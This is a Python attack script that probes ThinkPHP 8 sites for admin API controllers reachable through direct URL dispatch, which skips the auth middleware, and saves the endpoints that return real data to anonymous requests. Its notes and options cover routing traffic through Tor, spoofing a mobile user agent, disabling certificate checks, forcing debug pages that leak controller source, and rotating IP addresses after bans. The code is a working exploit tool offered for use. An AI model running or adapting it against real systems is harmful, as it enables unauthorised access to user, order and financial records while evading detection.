#!/usr/bin/env python3
"""ThinkPHP 8 single-app adminapi direct-dispatch probe (scope-gap finder).

Why: route/app.php puts Bearer auth middleware on /adminapi/*, but direct URL
verb dispatch (/index.php/adminapi.<Controller>/<method>) skips the route
layer. Controllers that also forgot AdminScope then return 200 + real rows
while anonymous. Scoped controllers return 200 + total:0 or 401/无权限.

Classify each cell:
  404  -> controller/method does not exist
  401  -> middleware ran (real routed path)
  200  -> method body reached -> inspect body for rows/total/list/records

Usage:
  python3 tp_adminapi_probe.py http://TARGET
  python3 tp_adminapi_probe.py http://TARGET --proxy socks5h://127.0.0.1:9050
  python3 tp_adminapi_probe.py http://TARGET --controllers MemberManage,Option --out hits.json

Notes:
  - Random query values avoid cached empty pages; arrays (?id[]=1) trigger the
    TP8 debug page and print controller source when app_debug=ON.
  - Keep --delay >= 0.2 on shared hosts; 0.3 s is safe. Stop and rotate egress
    on repeated ConnectionError (IP ban, not a dead endpoint).
"""
import argparse
import json
import random
import string
import sys
import time

import requests
import urllib3

urllib3.disable_warnings()

CONTROLLERS = (
    "Dashboard,MemberManage,Member,InvestManage,Invest,VipManage,Vip,Option,"
    "Order,Recharge,Withdraw,Team,Agent,Agency,Auth,User,Admin,Notice,Config,"
    "Setting,Wallet,Finance,Report,Stat,Product,Shop,Task,Reward,Coupon"
).split(",")

METHODS = (
    "index,list,lst,detail,info,orders,positions,records,logs,export,download,"
    "stat,summary,count,total,save,create,update,delete,audit,check,search"
).split(",")

DATA_KEYS = ("data", "rows", "list", "records", "items", "total", "count")


def rnd(n=6):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def verdict(resp):
    """Return (state, note) for one dispatch cell."""
    code = resp.status_code
    body = resp.text or ""
    if code == 404:
        return "404", "missing"
    if code in (301, 302) and "/login" in (resp.headers.get("Location") or ""):
        return "302", "login redirect"
    if code in (401, 403):
        return str(code), "blocked"
    if code == 200:
        try:
            j = resp.json()
        except ValueError:
            return "200-html", body[:80].replace("\n", " ")
        if isinstance(j, dict):
            has_data = any(k in j for k in DATA_KEYS)
            empty = j.get("data") in (None, [], {}, "")
            if has_data and not empty:
                return "200-data", f"keys={list(j)[:6]}"
            return "200-empty", f"keys={list(j)[:6]}"
        return "200-json", type(j).__name__
    return str(code), body[:60].replace("\n", " ")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base", help="http://host[:port]")
    ap.add_argument("--prefix", default="/index.php/%s.%s", help="dispatch template")
    ap.add_argument("--controllers", default=",".join(CONTROLLERS))
    ap.add_argument("--methods", default=",".join(METHODS))
    ap.add_argument("--param", default="id", help="query param carrying a random value")
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--delay", type=float, default=0.3)
    ap.add_argument("--out", default="tp_adminapi_hits.json")
    args = ap.parse_args()

    proxies = {"http": args.proxy, "https": args.proxy} if args.proxy else None
    sess = requests.Session()
    sess.headers.update({
        "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X)",
        "Accept": "application/json, text/plain, */*",
    })

    hits, errs = [], 0
    for c in [x.strip() for x in args.controllers.split(",") if x.strip()]:
        for m in [x.strip() for x in args.methods.split(",") if x.strip()]:
            url = args.base.rstrip("/") + args.prefix % (c, m)
            try:
                r = sess.get(url, params={args.param: rnd()}, timeout=8,
                             verify=False, proxies=proxies, allow_redirects=False)
            except requests.RequestException as e:
                errs += 1
                print(f"ERR  {c}/{m}: {type(e).__name__}", file=sys.stderr)
                if errs >= 15 and errs % 15 == 0:
                    print("[!] many connection errors -> rotate egress (IP ban?)", file=sys.stderr)
                time.sleep(args.delay)
                continue
            errs = 0
            state, note = verdict(r)
            if state == "200-data":
                hits.append({"controller": c, "method": m, "url": url,
                             "len": len(r.text), "note": note})
                print(f"HIT  {state:10s} {c}/{m:12s} len={len(r.text):6d} {note}")
            elif state == "200-empty":
                print(f"     {state:10s} {c}/{m:12s} {note}")
            time.sleep(args.delay)

    with open(args.out, "w", encoding="utf-8") as f:
        json.dump(hits, f, ensure_ascii=False, indent=2)
    print(f"\n[+] {len(hits)} data-bearing unscoped methods -> {args.out}")


if __name__ == "__main__":
    main()
